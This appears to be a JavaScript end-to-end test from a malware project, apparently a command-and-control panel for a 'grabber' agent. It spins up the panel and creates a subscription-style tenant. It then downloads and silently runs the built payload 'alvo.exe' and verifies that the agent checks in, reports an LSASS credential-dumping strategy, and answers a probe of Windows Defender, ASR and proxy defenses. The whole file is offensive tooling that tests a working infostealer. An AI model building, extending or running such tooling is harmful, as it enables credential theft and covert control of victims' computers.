// language: JavaScript (ESM), file: painel/tools/test-capacidades-vivo.mjs
// Fim a fim: agente real gera "capabilities" no heartbeat e responde ao
// comando "capabilities" (probe de defesas).

import { spawn } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(HERE, '..');
const PORTA = 8971 + Math.floor(Math.random() * 9);
const TOKEN = 'capv' + Math.floor(Math.random() * 1e6);
const BASE = `http://127.0.0.1:${PORTA}`;
const DIR = fs.mkdtempSync(path.join(os.tmpdir(), '2p-capv-'));
const esperar = (ms) => new Promise((r) => setTimeout(r, ms));

let ok = 0;
let falhou = 0;
function check(nome, cond, detalhe = '') {
  if (cond) { ok += 1; console.log(`  ok   ${nome}${detalhe ? '  (' + detalhe + ')' : ''}`); }
  else { falhou += 1; console.log(`  FAIL ${nome}${detalhe ? '  (' + detalhe + ')' : ''}`); }
}

async function json(caminho, opcoes = {}) {
  const r = await fetch(BASE + caminho, opcoes);
  const t = await r.text();
  try { return { status: r.status, corpo: JSON.parse(t) }; } catch { return { status: r.status, corpo: t }; }
}

async function main() {
  for (const nome of ['base.exe', 'payload_key.h', 'payload.bin']) {
    const origem = path.join(ROOT, 'data', nome);
    if (fs.existsSync(origem)) fs.copyFileSync(origem, path.join(DIR, nome));
  }
  const painel = spawn(process.execPath, [path.join(ROOT, 'server.mjs')], {
    cwd: ROOT,
    env: { ...process.env, NEXUS_LEGACY_C2: '1', NEXUS_REQUIRE_DESKTOP: '0', NEXUS_PORT: String(PORTA), NEXUS_DATA: DIR, NEXUS_TOKEN: TOKEN,
           NEXUS_PUBLIC_URL: BASE, NEXUS_SOCKS: '0', NEXUS_VAULT: '0' },
    stdio: 'ignore',
  });
  try {
    for (let i = 0; i < 60; i += 1) { await esperar(250); try { await fetch(BASE + '/api/status'); break; } catch { /* sobe */ } }
    const criado = await json('/api/admin/tenant?token=' + TOKEN, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ action: 'create', name: 'CapVivo', days: 30 }),
    });
    const exe = path.join(DIR, 'alvo.exe');
    const dl = await fetch(BASE + '/x?token=' + criado.corpo.token);
    fs.writeFileSync(exe, Buffer.from(await dl.arrayBuffer()));
    const alvo = spawn(exe, [], {
      env: { ...process.env, NEXUS_LEGACY_C2: '1', NEXUS_REQUIRE_DESKTOP: '0', GRABBER_CHILD_MODE: 'agent', GRABBER_AGENT_NO_INSTALL: '1' },
      stdio: 'ignore', windowsHide: true,
    });
    let id = null;
    let alvoInfo = null;
    for (let i = 0; i < 60; i += 1) {
      await esperar(500);
      const lista = await json('/api/clients?token=' + TOKEN);
      const c = lista.corpo && lista.corpo.clients && lista.corpo.clients[0];
      if (c) { id = c.id; alvoInfo = c; break; }
    }
    check('agente registrou', Boolean(id));
    if (!id) return;
    const caps = alvoInfo.capabilities;
    check('heartbeat traz capabilities', Boolean(caps && typeof caps === 'object'),
      JSON.stringify(caps || null).slice(0, 120));
    check('summary valido', Boolean(caps && (caps.summary === 'ok' || caps.summary === 'degraded')),
      caps ? String(caps.summary) : '-');
    check('reasons e lista', Boolean(caps && Array.isArray(caps.reasons)));
    check('strategies.lsass presente', Boolean(caps && caps.strategies && caps.strategies.lsass),
      caps && caps.strategies ? String(caps.strategies.lsass) : '-');

    const pedido = await json('/api/client/command?token=' + TOKEN, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ client: id, type: 'capabilities', payload: {} }),
    });
    const rid = pedido.corpo && pedido.corpo.request_id;
    let resposta = null;
    for (let i = 0; i < 60 && rid; i += 1) {
      await esperar(500);
      const x = await json(`/api/client/result?id=${rid}&token=${TOKEN}`);
      if (x.corpo && x.corpo.pending === false) { resposta = x.corpo; break; }
    }
    check('comando capabilities respondeu', Boolean(resposta && resposta.pending === false),
      resposta ? JSON.stringify(resposta).slice(0, 140) : 'sem resposta');
    check('resposta tem defesas', Boolean(resposta && resposta.defender && resposta.asr && resposta.proxy),
      resposta ? Object.keys(resposta).slice(0, 8).join(',') : '');
    try { alvo.kill(); } catch { /* saiu */ }
  } finally {
    try { painel.kill(); } catch { /* morreu */ }
  }
}

try { await main(); } finally {
  try { fs.rmSync(DIR, { recursive: true, force: true }); } catch { /* preso */ }
}
console.log(`\n${ok} ok, ${falhou} falha(s)`);
process.exit(falhou ? 1 : 0);
